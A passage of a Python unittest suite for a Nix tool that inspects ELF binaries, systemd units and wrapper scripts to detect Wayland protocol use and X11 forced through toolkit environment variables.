                "[Unit]\nPartOf=graphical-session.target\n[Service]\nExecStart=x\n"
            ),
            "PartOf=graphical-session.target",
        )
        self.assertEqual(
            D.unit_session_binding(
                "[Service]\nExecStart=x\n[Install]\nWantedBy=wayland-session@sway.target\n"
            ),
            "WantedBy=wayland-session@sway.target",
        )
        # ordering only, other targets, or the key in the wrong section
        for t in (
            "[Unit]\nAfter=graphical-session.target\n",
            "[Install]\nWantedBy=default.target\n",
            "[Service]\nPartOf=graphical-session.target\n",
            "[Unit]\n# PartOf=graphical-session.target\n",
        ):
            self.assertIsNone(D.unit_session_binding(t), t)

    def test_families(self):
        self.assertEqual(
            D.wayland_families(["zwlr_layer_shell_v1", "ext_workspace_manager_v1"]),
            ["layer-shell", "window-management"],
        )
        self.assertEqual(
            D.wayland_families(["zwlr_screencopy_manager_v1", "ext_image_copy_capture_manager_v1"]),
            ["screen-capture"],
        )
        for p in ("zxdg_output_manager_v1", "zwlr_data_control_manager_v1"):
            self.assertNotIn(p, D.PRIVILEGED_WAYLAND)

    def test_search_rodata_only(self):
        names = b"\0zwlr_layer_shell_v1\0ext_session_lock_manager_v1\0xdg_wm_base\0"
        img = _elf64(rodata=names)
        needed, runpath, ranges = D.parse_elf(img)
        self.assertEqual((needed, runpath), ([], []))
        self.assertEqual(len(ranges), 1)
        self.assertEqual(
            D.ExecScanner._search(img, ranges),
            {"zwlr_layer_shell_v1", "ext_session_lock_manager_v1"},
        )
        # outside .rodata (e.g. debug strings in .data): ignored
        img = _elf64(other=names)
        self.assertEqual(D.ExecScanner._search(img, D.parse_elf(img)[2]), frozenset())

    def test_catalog_says_nothing(self):
        names = b"zwlr_layer_shell_v1\0zwlr_foreign_toplevel_manager_v1\0"
        for marker in D.CATALOG_MARKERS:
            img = _elf64(rodata=names + marker.encode() + b"\0")
            self.assertEqual(D.ExecScanner._search(img, D.parse_elf(img)[2]), frozenset(), marker)

    def test_ranges_merged_and_clamped(self):
        self.assertEqual(
            D.merge_ranges([(10, 5), (0, 4), (12, 10), (100, 5)], 50), [(0, 4), (10, 12)]
        )
        self.assertEqual(D.merge_ranges([(-5, 10), (40, 100)], 50), [(0, 5), (40, 10)])
        self.assertEqual(D.merge_ranges([(60, 10), (3, 0)], 50), [])

    def test_crafted_sections_scan_fast(self):
        """4095 .rodata sections over a 16 MiB file: every byte is searched
        once."""
        import struct
        import time

        size = 16 * 1024 * 1024
        n = 4095
        shstr = b"\0.rodata\0"
        shoff = 64 + len(shstr)
        hdr = b"\x7fELF" + bytes([2, 1, 1]) + b"\0" * 9
        hdr += struct.pack("<HHIQQQIHHHHHH", 3, 62, 1, 0, 0, shoff, 0, 64, 0, 0, 64, n + 1, 1)
        sh = struct.pack("<IIQQQQIIQQ", 0, 0, 0, 0, 0, 0, 0, 0, 1, 0)
        sh += struct.pack("<IIQQQQIIQQ", 0, 3, 0, 0, 64, len(shstr), 0, 0, 1, 0)
        sh += struct.pack("<IIQQQQIIQQ", 1, 1, 0, 0, 0, size, 0, 0, 1, 0) * (n - 1)
        img = bytearray(hdr + shstr + sh)
        img += b"\0" * (size - len(img))
        img = bytes(img)
        t0 = time.perf_counter()
        ranges = D.parse_elf(img)[2]
        self.assertEqual(ranges, [(0, size)])
        self.assertEqual(D.ExecScanner._search(img, ranges), frozenset())
        self.assertLess(time.perf_counter() - t0, 1.0)

    def test_dynamic_lists_capped(self):
        self.assertLessEqual(D.MAX_NEEDED, 256)
        self.assertLessEqual(D.MAX_RUNPATH, 64)

    def test_library_of_another_package_counts_once(self):
        own = {"/nix/store/" + "a" * 32 + "-app-1.0"}
        other = "/nix/store/" + "b" * 32 + "-toolkit-1.0/lib/libtk.so"
        prog = "/nix/store/" + "a" * 32 + "-app-1.0/bin/app"
        two = frozenset({"zwlr_layer_shell_v1", "ext_session_lock_manager_v1"})
        lib = D.Hit(other, two, False, [prog, other], D.store_root_of(prog))
        # an app linking a toolkit library with two families: one family
        self.assertEqual(D.wayland_signal([lib], own)[0], ["layer-shell"])
        # the same names in the package's own library or program: two
        own_lib = D.Hit(prog.replace("bin/app", "lib/libapp.so"), two, False, [prog])
        self.assertEqual(len(D.wayland_signal([own_lib], own)[0]), 2)
        self.assertEqual(len(D.wayland_signal([D.Hit(prog, two, True, [prog])], own)[0]), 2)
        # a program that already has one of the library's families: no more
        p1 = D.Hit(prog, frozenset({"zwlr_layer_shell_v1"}), True, [prog])
        self.assertEqual(D.wayland_signal([p1, lib], own)[0], ["layer-shell"])
        # a library with a family the program does not have adds it
        cap = D.Hit(
            other,
            frozenset({"zwlr_screencopy_manager_v1"}),
            False,
            [prog, other],
            D.store_root_of(prog),
        )
        self.assertEqual(D.wayland_signal([p1, cap], own)[0], ["layer-shell", "screen-capture"])
        self.assertEqual(
            D.chain_text([prog, other], own),
            "bin/app -> toolkit-1.0/lib/libtk.so (another package)",
        )
        # a program of another package (a wrapper's target) with its own
        # library: that library is part of the program and counts in full
        oprog = other.replace("lib/libtk.so", "bin/shell")
        olib = D.Hit(other, two, False, [prog, oprog, other], D.store_root_of(oprog))
        self.assertEqual(len(D.wayland_signal([olib], own)[0]), 2)

    def test_per_file_families(self):
        own = {"/nix/store/" + "a" * 32 + "-app-1.0"}
        prog = "/nix/store/" + "a" * 32 + "-app-1.0/bin/app"
        other = "/nix/store/" + "b" * 32 + "-rt-1.0/lib/librt.so"
        p1 = D.Hit(prog, frozenset({"zwlr_layer_shell_v1"}), True, [prog])
        lib = D.Hit(
            other,
            frozenset({"ext_session_lock_manager_v1", "zwlr_foreign_toplevel_manager_v1"}),
            False,
            [prog, other],
            D.store_root_of(prog),
        )
        fams, used = D.wayland_signal([p1, lib], own)
        self.assertEqual(fams, ["layer-shell", "session-lock"])
        # what each file added, not the total
        self.assertEqual([added for _h, added in used], [["layer-shell"], ["session-lock"]])

    def test_socket_activated_unit(self):
        bound = "[Unit]\nPartOf=graphical-session.target\n"
        self.assertTrue(
            D.unit_socket_activated("foot-server.service", bound + "Requires=%N.socket\n", set())
        )
        self.assertTrue(
            D.unit_socket_activated("srv.service", bound + "BindsTo=srv.socket\n", set())
        )
        self.assertTrue(D.unit_socket_activated("srv.service", bound, {"srv.socket"}))
        # another unit's socket, or the key outside [Unit]: no
        self.assertFalse(D.unit_socket_activated("srv.service", bound, {"other.socket"}))
        self.assertFalse(
            D.unit_socket_activated("srv.service", "[Service]\nRequires=%N.socket\n", set())
        )

    def test_unit_bus_name(self):
        self.assertEqual(
            D.unit_bus_name("[Unit]\nBusName=x\n[Service]\nType=dbus\nBusName=org.example.A\n"),
            "org.example.A",
        )
        self.assertIsNone(D.unit_bus_name("[Service]\nExecStart=x\n"))

    def test_not_elf(self):
        self.assertIsNone(D.parse_elf(b"#!/bin/sh\nexec foo\n" + b"\0" * 64))
        # truncated headers: parsed as far as possible, whole file searched
        self.assertEqual(D.parse_elf(b"\x7fELF\x02\x01" + b"\xff" * 58), ([], [], None))


class WaylandClientDetection(unittest.TestCase):
    """ExecScanner.wayland_window (wayland-only.md 2.6) over a fake store:
    the program, then the shared objects of the packages reached."""

    def setUp(self):
        import tempfile

        self.tmp = tempfile.TemporaryDirectory()
        self.store = os.path.join(self.tmp.name, "store") + "/"
        os.makedirs(self.store)

    def tearDown(self):
        self.tmp.cleanup()

    def put(self, rel, data, mode=0o755):
        p = os.path.join(self.store, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "wb") as f:
            f.write(data)
        os.chmod(p, mode)
        return p

    def scan(self, *progs):
        return D.ExecScanner(store=self.store).wayland_window(list(progs))

    def test_marker_in_program(self):
        prog = self.put("a-app/bin/app", _elf64(rodata=b"\0xdg_wm_base\0"))
        self.assertEqual(self.scan(prog), ([prog], True))
        # only in .rodata: a debug string elsewhere says nothing
        prog = self.put("b-app/bin/app", _elf64(other=b"\0xdg_wm_base\0"))
        self.assertEqual(self.scan(prog), (None, True))
        # privileged or core protocol names are not the marker
        prog = self.put("c-app/bin/app", _elf64(rodata=b"\0wl_compositor\0wl_shell\0"))
        self.assertEqual(self.scan(prog), (None, True))

    def test_fhs_root_libraries(self):
        """FHS mode: a vendor program with no RUNPATH finds its toolkit in
        the FHS root (its ld.so.cache). The search looks the name up there
        (root_lib); a DT_NEEDED name it cannot resolve there either cuts
        the search short, so X11 is not kept on an incomplete search."""
        prog = self.put("v-app/opt/app/app", _elf64_dynamic(needed=["libtk.so.3"]))
        lib = self.put("t-tk/lib/libtk.so.3", _elf64(rodata=b"\0xdg_wm_base\0"))
        s = D.ExecScanner(store=self.store)
        self.assertEqual(
            s.wayland_window([prog], lambda n: lib if n == "libtk.so.3" else None),
            ([prog, lib], True),
        )
        s = D.ExecScanner(store=self.store)
        self.assertEqual(s.wayland_window([prog], lambda n: None), (None, False))
        self.assertEqual(s.file_chooser_portal([prog], lambda n: None), (None, False))
        # outside FHS mode an unresolved name is not looked up (as before)
        self.assertEqual(D.ExecScanner(store=self.store).wayland_window([prog]), (None, True))

    def test_plugin_of_the_package(self):
        """A backend the program's package ships (a plugin it loads from
        its own tree), also as a link into another package (a wrapper's
        copy of the program next to links to its libraries)."""
        prog = self.put("a-app/bin/app", _elf64(rodata=b"\0hello\0"))
        self.assertEqual(self.scan(prog), (None, True))
        plug = self.put("a-app/lib/app/plugins/video/libwl.so", _elf64(rodata=b"xdg_wm_base\0"))
        self.assertEqual(self.scan(prog), ([prog, plug], True))
        real = self.put("u-app/lib/app/libcore.so.1", _elf64(rodata=b"xdg_wm_base\0"))
        prog = self.put("w-app/lib/app/app", _elf64(rodata=b"\0"))
        os.symlink(real, os.path.join(self.store, "w-app/lib/app/libcore.so.1"))
        self.assertEqual(self.scan(prog), ([prog, real], True))

    def test_own_package_any_elf(self):
        """A vendor build whose script starts the real program by a
        relative path ("$HERE/brave") under opt/ or share/, outside lib/:
        every ELF file of the app's own package."""
        script = self.put("b-app/bin/app", b'#!/bin/sh\nexec "$HERE/app" "$@"\n')
        self.put("b-app/share/doc/README", b"xdg_wm_base\n", 0o644)  # not ELF
        self.put("b-app/opt/vendor/app/data.bin", _elf64(rodata=b"\0"), 0o644)  # no x, no .so
        prog = self.put("b-app/opt/vendor/app/app", _elf64(rodata=b"\0xdg_wm_base\0"))
        self.assertEqual(self.scan(script), ([script, prog], True))
        os.remove(prog)
        self.assertEqual(self.scan(script), (None, True))
        # too deep in the own package: not searched, and said so
        self.put("c-app/bin/app", b"#!/bin/sh\n")
        self.put("c-app/" + "d/" * (D.OWN_DEPTH + 1) + "deep", _elf64(rodata=b"xdg_wm_base\0"))
        self.assertEqual(self.scan(self.store + "c-app/bin/app"), (None, False))

    def test_library_package_lib_only(self):
        """The package of a library (not the app's own): shared objects
        under lib/, PLUGIN_DEPTH down, only."""
        s = D.ExecScanner(store=self.store)
        root = self.store + "q-lib"
        ok = self.put("q-lib/lib/a/b/c/d/libwl.so", _elf64(rodata=b"xdg_wm_base\0"))
        self.put("q-lib/lib/libwl.so.txt", _elf64(rodata=b"xdg_wm_base\0"))
        self.put("q-lib/share/libwl.so", _elf64(rodata=b"xdg_wm_base\0"))
        self.put("q-lib/bin/tool", _elf64(rodata=b"xdg_wm_base\0"))
        self.assertEqual(s._package_files(root, False), ([ok], False))
        self.put("q-lib/lib/a/b/c/d/e/libdeep.so", _elf64(rodata=b"xdg_wm_base\0"))
        s = D.ExecScanner(store=self.store)
        self.assertEqual(s._package_files(root, False), ([ok], True))

    def test_depth_cut_only_hides_candidates(self):
        """A tree deeper than the depth bound with no file the search would
        read (Python sources, javadoc) is no cut; one with such a file is."""
        s = D.ExecScanner(store=self.store)
        prog = self.put("d-app/bin/app", _elf64(rodata=b"\0"))
        deep = "d-app/" + "d/" * (D.OWN_DEPTH + 2)
        self.put(deep + "x.py", b"print()\n", 0o644)
        self.put("d-lib/lib/" + "d/" * (D.PLUGIN_DEPTH + 2) + "x.txt", b"", 0o644)
        self.assertEqual(s._package_files(self.store + "d-app", True), ([prog], False))
        self.assertEqual(s._package_files(self.store + "d-lib", False), ([], False))
        self.assertEqual(s.wayland_window([prog]), (None, True))
        self.put(deep + "x", _elf64(rodata=b"\0"))
        s = D.ExecScanner(store=self.store)
        self.assertEqual(s._package_files(self.store + "d-app", True), ([prog], True))

    def test_named_library_dirs(self):
        """A Qt 5 app's Wayland platform plugin is only on QT_PLUGIN_PATH,
        in its wrapper. The shared objects under a lib/ directory a wrapper
        names, and a library it names, are searched; a share/ directory is
        not, nor the RUNPATH strings of an ELF file that is no binary
        wrapper."""
        h = "a" * 16 + "b" * 16  # a store hash
        plug = self.put(
            h + "-qtwl/lib/qt/plugins/shell/libxdg-shell.so",
            _elf64(rodata=b"\0xdg_wm_base\0"),
            0o644,
        )
        plugdir = self.store + h + "-qtwl/lib/qt/plugins"
        prog = self.put(h[::-1] + "-app/bin/.app-wrapped", _elf64(rodata=b"\0"))
        script = self.put(
            h[::-1] + "-app/bin/app",
            f"#!/bin/sh\nexport QT_PLUGIN_PATH={plugdir}\nexec {prog}\n".encode(),
        )
        self.assertEqual(self.scan(script), ([script, plug], True))
        # a share/ directory is not walked
        self.put(h + "-data/share/x/libxdg.so", _elf64(rodata=b"xdg_wm_base\0"), 0o644)
        script = self.put(
            h[::-1] + "-app/bin/app",
            f"#!/bin/sh\nexport XDG_DATA_DIRS={self.store}{h}-data/share\n".encode(),
        )
        self.assertEqual(self.scan(script), (None, True))
        # a library a wrapper names (LD_PRELOAD)
        script = self.put(
            h[::-1] + "-app/bin/app",
            f"#!/bin/sh\nexport LD_PRELOAD={plug}\n".encode(),
        )
        self.assertEqual(self.scan(script), ([script, plug], True))
        # a binary wrapper: the makeCWrapper command it embeds
        cmd = f"makeCWrapper '{prog}' --prefix 'QT_PLUGIN_PATH' ':' '{plugdir}'"
        bw = self.put(h[::-1] + "-app/bin/bw", _elf64(rodata=cmd.encode() + b"\0"))
        self.assertEqual(self.scan(bw), ([bw, plug], True))
        # an ELF file without it: its RUNPATH-like strings name nothing
        other = self.put(h[::-1] + "-app/bin/other", _elf64(rodata=plugdir.encode() + b"\0"))
        self.assertEqual(self.scan(other), (None, True))
        # a bound on the named directories makes the search incomplete
        dirs = []
        for i in range(D.MAX_NAMED_DIRS + 1):
            d = self.store + f"{i:032d}-x/lib"
            os.makedirs(d, exist_ok=True)
            dirs.append(d)
        script = self.put(
            h[::-1] + "-app/bin/app",
            ("#!/bin/sh\nexport LD_LIBRARY_PATH=" + ":".join(dirs) + "\n").encode(),
        )
        self.assertEqual(self.scan(script), (None, False))

    def test_outside_the_store_and_missing(self):
        outside = os.path.join(self.tmp.name, "app")
        with open(outside, "wb") as f:
            f.write(_elf64(rodata=b"xdg_wm_base\0"))
        self.assertEqual(self.scan(outside), (None, True))
        self.assertEqual(self.scan(self.store + "x-gone/bin/app"), (None, True))
        self.assertEqual(self.scan(), (None, True))

    def test_plugins_bounded(self):
        """A bound that cuts the search makes it incomplete."""
        prog = self.put("a-app/bin/app", _elf64(rodata=b"\0"))
        for i in range(D.MAX_PLUGINS + 5):
            self.put(f"a-app/lib/p/lib{i:05d}.so", b"not elf", 0o644)
        s = D.ExecScanner(store=self.store)
        files, cut = s._package_files(self.store + "a-app", True)
        self.assertEqual((len(files), cut), (D.MAX_PLUGINS, True))
        self.assertEqual(s.wayland_window([prog]), (None, False))
        # exactly at the bound: nothing left out
        prog = self.put("e-app/bin/app", _elf64(rodata=b"\0"))
        for i in range(D.MAX_PLUGINS - 1):
            self.put(f"e-app/lib/p/lib{i:05d}.so", b"not elf", 0o644)
        self.assertEqual(self.scan(prog), (None, True))

    def test_dlopen_bound_incomplete(self):
        many = b"".join(b"\0lib%d.so" % i for i in range(D.MAX_DLOPEN + 1)) + b"\0"
        prog = self.put("a-app/bin/app", _elf64(rodata=many))
        self.assertEqual(self.scan(prog), (None, False))
        few = b"".join(b"\0lib%d.so" % i for i in range(D.MAX_DLOPEN)) + b"\0"
        prog = self.put("b-app/bin/app", _elf64(rodata=few))
        self.assertEqual(self.scan(prog), (None, True))

    def test_byte_budget_not_cached(self):
        """A file cut short by the scan's byte budget is no final answer
        for a later app of the same build, and the search that hit the
        budget is incomplete."""
        pad = b"\0" * 600
        b_prog = self.put("b-app/bin/app", _elf64(rodata=pad + b"xdg_wm_base\0"))
        a_prog = self.put("a-app/bin/app", _elf64(rodata=pad + b"\0"))
        old = D.MAX_SCAN_BYTES
        D.MAX_SCAN_BYTES = 1000
        try:
            s = D.ExecScanner(store=self.store)
            self.assertEqual(s.wayland_window([b_prog]), ([b_prog], True))
            s = D.ExecScanner(store=self.store)
            self.assertEqual(s.wayland_window([a_prog, b_prog]), (None, False))
            self.assertEqual(s.wayland_window([b_prog]), ([b_prog], True))
        finally:
            D.MAX_SCAN_BYTES = old

    def test_per_file_bound_incomplete(self):
        prog = self.put("a-app/bin/app", _elf64(rodata=b"\0" * 64 + b"xdg_wm_base\0"))
        old = D.MAX_FILE_BYTES
        D.MAX_FILE_BYTES = 32
        try:
            s = D.ExecScanner(store=self.store)
            self.assertEqual(s.wayland_window([prog]), (None, False))
            self.assertEqual(s.wayland_window([prog]), (None, False))  # cached, still cut
        finally:
            D.MAX_FILE_BYTES = old

    def test_dlopen_names(self):
        data = (
            b"\0libSDL3.so.0\0SDL3_VERSION\0x.so\0lib.so\0libfoo.so.1.2\0"
            b"/nix/store/abc-x/lib/libbar.so\0not libbaz.so\0libqux.sox\0libSDL3.so.0\0"
        )
        self.assertEqual(
            D.dlopen_names(data, [(0, len(data))]),
            (["libSDL3.so.0", "libfoo.so.1.2", "/nix/store/abc-x/lib/libbar.so"], False),
        )
        many = b"".join(b"\0lib%d.so" % i for i in range(D.MAX_DLOPEN + 10)) + b"\0"
        names, more = D.dlopen_names(many, [(0, len(many))])
        self.assertEqual((len(names), more), (D.MAX_DLOPEN, True))

    def test_elf_imports(self):
        """X11-only evidence: an undefined, global .dynsym entry of an X11
        connection call; a definition, a weak reference or the name in
        .rodata are none."""
        W = D.X11_CONNECT_SYMBOLS
        img = _elf64(dynsym=[("XOpenDisplay", False, 1), ("XFlush", False, 1)])
        self.assertEqual(D.elf_imports(img, W), ["XOpenDisplay"])
        img = _elf64(dynsym=[("xcb_connect", False, 1), ("XtOpenApplication", False, 1)])
        self.assertEqual(D.elf_imports(img, W), ["XtOpenApplication", "xcb_connect"])
        for syms in (
            [("XOpenDisplay", True, 1)],  # libX11 itself defines it ...
            [("XOpenDisplay", True, 1), ("xcb_connect", False, 1)],  # ... and calls libxcb
            [("XtOpenApplication", True, 1), ("XOpenDisplay", False, 1)],  # libXt
            [("XOpenDisplay", False, 2)],  # weak: optional
            [("XOpenDisplayX", False, 1), ("_XOpenDisplay2", False, 1)],
            [],
        ):
            self.assertEqual(D.elf_imports(_elf64(dynsym=syms), W), [], syms)
        self.assertEqual(D.elf_imports(_elf64(rodata=b"\0XOpenDisplay\0"), W), [])
        self.assertEqual(D.elf_imports(b"#!/bin/sh\n" + b"\0" * 64, W), [])
        self.assertEqual(D.elf_imports(b"\x7fELF\x02\x01" + b"\xff" * 58, W), [])

    def test_x11_client_program_and_own_package(self):
        """The program itself, or an ELF file of its own package (a JDK's
        libawt_xawt.so next to its java launcher)."""
        x = [("XOpenDisplay", False, 1)]
        prog = self.put("a-app/bin/app", _elf64(dynsym=x))
        s = D.ExecScanner(store=self.store)
        self.assertEqual(s.x11_client([prog]), ([prog], "XOpenDisplay"))
        java = self.put("j-jre/bin/java", _elf64(dynsym=[("dlopen", False, 1)]))
        awt = self.put("j-jre/lib/libawt_xawt.so", _elf64(dynsym=x), 0o644)
        self.assertEqual(s.x11_client([java]), ([java, awt], "XOpenDisplay"))
        # an Xt program opens the display through Xt (xterm, xeyes)
        xt = self.put("x-term/bin/xterm", _elf64(dynsym=[("XtOpenApplication", False, 1)]))
        self.assertEqual(s.x11_client([xt]), ([xt], "XtOpenApplication"))
        # linking libX11 without calling into it, or a script: nothing
        plain = self.put("p-app/bin/app", _elf64(dynsym=[("XFlush", False, 1)]))
        script = self.put("s-app/bin/app", b"#!/bin/sh\nexec python3 -m app\n")
        self.assertIsNone(s.x11_client([plain, script]))
        self.assertIsNone(s.x11_client([]))

    def test_x11_client_direct_needed_only(self):
        """A library in the program's own DT_NEEDED list counts, its own
        dependencies (Mesa's GL pulling libX11) and the rest of a library
        package do not."""
        x = [("XOpenDisplay", False, 1)]
        prog = self.put("a-app/bin/app", _elf64(dynsym=[("glClear", False, 1)]))
        gl = self.put("g-gl/lib/libGL.so.1", _elf64(dynsym=[("dlopen", False, 1)]), 0o644)
        self.put("g-gl/lib/dri/libx11_backend.so", _elf64(dynsym=x), 0o644)
        glx = self.put("m-mesa/lib/libGLX_mesa.so.0", _elf64(dynsym=x), 0o644)
        s = D.ExecScanner(store=self.store)
        # DT_NEEDED as parse_elf would report it (the fake ELF has none)
        s._elf[prog] = (["libGL.so.1"], [self.store + "g-gl/lib"], None)
        s._elf[gl] = (["libGLX_mesa.so.0"], [self.store + "m-mesa/lib"], None)
        self.assertIsNone(s.x11_client([prog]))
        tk = self.put("t-tk/lib/libtk.so", _elf64(dynsym=x), 0o644)
        s = D.ExecScanner(store=self.store)
        s._elf[prog] = (
            ["libGL.so.1", "libtk.so"],
            [self.store + "g-gl/lib", self.store + "t-tk/lib"],
            None,
        )
        self.assertEqual(s.x11_client([prog]), ([prog, tk], "XOpenDisplay"))
        self.assertNotIn(glx, s._imports)

    def test_x11_forced_by_wrapper(self):
        """A wrapper that sets a toolkit's backend variable to X11 only
        (wayland-only.md 2.6, "X11 forced by a wrapper"): the program it
        runs uses X11 whatever Wayland code it carries. (The fake store is
        not under /nix/store, so a wrapper's exec targets are not followed
        here: the wrapper ends its chain. lib/tests/default.nix covers the
        chain to the real program.)"""
        prog = self.put("a-app/libexec/app", _elf64(rodata=b"\0xdg_wm_base\0"))

        def forced(text, name="w"):
            w = self.put(f"{name}-wrap/bin/app", text.encode())
            return w, D.ExecScanner(store=self.store).x11_forced([w])

        # makeShellWrapper's --set, a hand-written export, a prefix assignment
        for text, setting in (
            (
                f'#!/bin/sh\nexport SDL_VIDEODRIVER=\'x11\'\nexec -a "$0" "{prog}" "$@"\n',
                "SDL_VIDEODRIVER=x11",
            ),
            (f'#!/bin/sh\nexport GDK_BACKEND=x11\nexec {prog} "$@"\n', "GDK_BACKEND=x11"),
            (f'#!/bin/sh\nQT_QPA_PLATFORM=xcb exec "{prog}" "$@"\n', "QT_QPA_PLATFORM=xcb"),
            (
                f'#!/bin/sh\nexport QT_QPA_PLATFORM="xcb:nomitshm"\nexec {prog}\n',
                "QT_QPA_PLATFORM=xcb:nomitshm",
            ),
            (f"#!/bin/sh\nexport SDL_VIDEO_DRIVER=X11\nexec {prog}\n", "SDL_VIDEO_DRIVER=X11"),
            (
                f"#!/bin/sh\nunset GDK_BACKEND\nexport GDK_BACKEND=x11\nexec {prog}\n",
                "GDK_BACKEND=x11",
            ),
        ):
            w, got = forced(text)
            self.assertIsNotNone(got, text)
            chain, setter, var, value = got
            self.assertEqual((f"{var}={value}", chain, setter), (setting, [w], w), text)
        # not forced: a default the environment overrides, a list with
        # another backend, another value, an expansion, an unset or a later
        # assignment after it, a name inside another word or a string
        for text in (
            f"#!/bin/sh\nexport SDL_VIDEODRIVER=${{SDL_VIDEODRIVER-'x11'}}\nexec {prog}\n",
            f"#!/bin/sh\nexport SDL_VIDEODRIVER=${{SDL_VIDEODRIVER:-x11}}\nexec {prog}\n",
            f"#!/bin/sh\nexport SDL_VIDEODRIVER='wayland,x11'\nexec {prog}\n",
            f"#!/bin/sh\nexport QT_QPA_PLATFORM='wayland;xcb'\nexec {prog}\n",
            f"#!/bin/sh\nexport GDK_BACKEND=wayland\nexec {prog}\n",
            f"#!/bin/sh\nexport GDK_BACKEND=$X\nexec {prog}\n",
            f"#!/bin/sh\nexport GDK_BACKEND=x11$X\nexec {prog}\n",
            f"#!/bin/sh\nexport GDK_BACKEND=\nexec {prog}\n",
            f"#!/bin/sh\nexport GDK_BACKEND=x11\nunset GDK_BACKEND\nexec {prog}\n",
            f"#!/bin/sh\nexport GDK_BACKEND=x11\nunset -v A GDK_BACKEND\nexec {prog}\n",
            f"#!/bin/sh\nexport GDK_BACKEND=x11\nexport GDK_BACKEND=wayland\nexec {prog}\n",
            f"#!/bin/sh\nexport MY_GDK_BACKEND=x11\nexec {prog}\n",
            f'#!/bin/sh\necho "GDK_BACKEND=x11"\nexec {prog}\n',
            f"#!/bin/sh\nexec {prog}\n",
            # a comment: a whole line, after a command, with no space
            f"#!/bin/sh\n# export GDK_BACKEND=x11\nexec {prog}\n",
            f"#!/bin/sh\n  #GDK_BACKEND=x11\nexec {prog}\n",
            f"#!/bin/sh\nexec {prog} # needs SDL_VIDEODRIVER=x11 on old SDL\n",
            "#!/bin/sh\nexport GDK_BACKEND=x11 # QT_QPA_PLATFORM=xcb\n"
            f"export GDK_BACKEND=wayland\nexec {prog}\n",
        ):
            self.assertIsNone(forced(text)[1], text)
        # a binary wrapper: the makeCWrapper command it embeds. --set
        # counts, a later --set-default leaves it, --unset undoes it, and
        # --set-default alone is not forced
        set_ = " \\\n    --set 'QT_QPA_PLATFORM' 'xcb'"
        for i, (args, want) in enumerate(
            (
                (set_, True),
                (set_ + " \\\n    --set-default 'QT_QPA_PLATFORM' 'wayland'", True),
                (set_ + " \\\n    --unset 'QT_QPA_PLATFORM'", False),
                (" \\\n    --set-default 'QT_QPA_PLATFORM' 'xcb'", False),
            )
        ):
            img = f"\0{prog}\0\nmakeCWrapper '{prog}'{args}\n".encode()
            w = self.put(f"b{i}-wrap/bin/app", _elf64(other=img))
            got = D.ExecScanner(store=self.store).x11_forced([w])
            self.assertEqual(got, ([w], w, "QT_QPA_PLATFORM", "xcb") if want else None, args)
        # a chain of wrappers: an outer setting reaches the program unless
        # an inner wrapper sets the variable again; the report names the
        # wrapper that set it
        inner = self.put("d-wrap/bin/inner", f"#!/bin/sh\nexec {prog}\n".encode())
        inner2 = self.put(
            "f-wrap/bin/inner", f"#!/bin/sh\nexport SDL_VIDEODRIVER=wayland\nexec {prog}\n".encode()
        )
        for target, want in ((inner, True), (inner2, False)):
            outer = self.put(
                "e-wrap/bin/app", f"#!/bin/sh\nexport SDL_VIDEODRIVER=x11\nexec {target}\n".encode()
            )
            s = D.ExecScanner(store=self.store)
            nxt = {outer: [target], target: [prog]}
            s._run_targets = lambda _d, real, _s, nxt=nxt: (nxt.get(real, []), False)
            got = s.x11_forced([outer])
            if want:
                self.assertEqual(got, ([outer, target, prog], outer, "SDL_VIDEODRIVER", "x11"))
            else:
                self.assertIsNone(got)
        s = D.ExecScanner(store=self.store)
        self.assertIsNone(s.x11_forced([prog]))
        self.assertIsNone(s.x11_forced([]))

    def test_x11_forced_by_environment(self):
        """The app's own environment (the profile's, set before the first
        program starts) forces X11 too; a wrapper's default leaves it, a
        wrapper's own value replaces it (wayland-only.md 2.6)."""
        prog = self.put("a-app/libexec/app", _elf64(rodata=b"\0xdg_wm_base\0"))
        env = {"GDK_BACKEND": "x11", "OTHER": "x"}

        def forced(text, env, name="w"):
            w = self.put(f"{name}-wrap/bin/app", text.encode())
            return w, D.ExecScanner(store=self.store).x11_forced([w], env)

        plain = f"#!/bin/sh\nexec {prog}\n"
        w, got = forced(plain, env)
        self.assertEqual(got, ([w], None, "GDK_BACKEND", "x11"))
        self.assertEqual(
            D.ExecScanner(store=self.store).x11_forced([prog], env),
            ([prog], None, "GDK_BACKEND", "x11"),
        )
        # a default keeps the app's value, and alone it is not forced
        for text in (
            f"#!/bin/sh\nexport GDK_BACKEND=${{GDK_BACKEND-'wayland'}}\nexec {prog}\n",
            f'#!/bin/sh\nexport GDK_BACKEND="${{GDK_BACKEND:-wayland}}"\nexec {prog}\n',
            f"#!/bin/sh\nexport GDK_BACKEND=${{GDK_BACKEND:=wayland}}\nexec {prog}\n",
        ):
            w, got = forced(text, env)
            self.assertEqual(got, ([w], None, "GDK_BACKEND", "x11"), text)
            self.assertIsNone(forced(text.replace("wayland", "x11"), {})[1], text)
        # replaced, unset, or not forcing
        for text, e in (
            (f"#!/bin/sh\nexport GDK_BACKEND=wayland\nexec {prog}\n", env),
            (f"#!/bin/sh\nexport GDK_BACKEND=$OTHER\nexec {prog}\n", env),
            (f"#!/bin/sh\nunset GDK_BACKEND\nexec {prog}\n", env),
            (plain, {"GDK_BACKEND": None}),
            (plain, {"GDK_BACKEND": "x11,wayland"}),
            (plain, {"QT_QPA_PLATFORM": "xcb;wayland"}),
            (plain, {"SDL_VIDEODRIVER": ""}),
            (plain, {"ELECTRON_OZONE_PLATFORM_HINT": "auto"}),
            (plain, None),
        ):
            self.assertIsNone(forced(text, e)[1], (text, e))
        w, got = forced(plain, {"ELECTRON_OZONE_PLATFORM_HINT": "x11"})
        self.assertEqual(got, ([w], None, "ELECTRON_OZONE_PLATFORM_HINT", "x11"))
        # a binary wrapper's --set-default keeps it as well
        img = (
            f"\0{prog}\0\nmakeCWrapper '{prog}' \\\n    --set-default 'GDK_BACKEND' 'wayland'\n"
        ).encode()
        w = self.put("b-wrap/bin/app", _elf64(other=img))
        got = D.ExecScanner(store=self.store).x11_forced([w], env)
        self.assertEqual(got, ([w], None, "GDK_BACKEND", "x11"))

    def test_x11_forced_in_code(self):
        """A program that selects Qt's xcb platform in its own code
        (wayland-only.md 2.6, "X11 forced in a program's own code"): its
        .rodata holds the C string QT_QPA_PLATFORM=xcb, or QT_QPA_PLATFORM
        with the C string xcb next to it, and Qt's xcb platform plugin is
        in its package or in the package of a library it links."""
        ld = "/nix/store/" + "l" * 32 + "-glibc/lib/ld-linux-x86-64.so.2"
        plugin = "lib/qt/plugins/platforms/libqxcb.so"

